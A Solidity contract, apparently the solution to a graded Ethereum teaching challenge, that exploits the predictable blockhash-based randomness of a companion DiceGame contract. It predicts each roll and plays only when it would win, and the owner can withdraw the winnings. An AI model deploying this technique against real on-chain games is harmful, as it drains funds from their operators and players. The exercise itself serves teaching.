pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

/// @title RiggedRoll
/// @notice Predicts DiceGame outcomes and only rolls when the result wins
contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error WithdrawFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////

    uint256 private constant ROLL_PRICE = 0.002 ether;
    uint256 private constant DICE_SIDES = 16;
    uint256 private constant MAX_WINNING_ROLL = 5;

    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Accepts plain ETH transfers used to pay for rolls
    receive() external payable {}

    /// @notice Rolls the dice only when the predicted result is a winner
    function riggedRoll() external {
        uint256 available = address(this).balance;
        if (available < ROLL_PRICE) revert NotEnoughETH(ROLL_PRICE, available);

        uint256 roll = _predictRoll();
        if (roll > MAX_WINNING_ROLL) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_PRICE }();
    }

    /// @notice Sends ETH held by this contract to another address
    /// @param _addr Recipient of the funds
    /// @param _amount Amount in wei
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool success, ) = payable(_addr).call{ value: _amount }("");
        if (!success) revert WithdrawFailed(_addr, _amount);
    }

    /// @dev Must mirror the hashing in DiceGame.rollTheDice
    function _predictRoll() private view returns (uint256) {
        bytes32 previousHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(previousHash, address(diceGame), diceGame.nonce()));
        return uint256(hash) % DICE_SIDES;
    }
}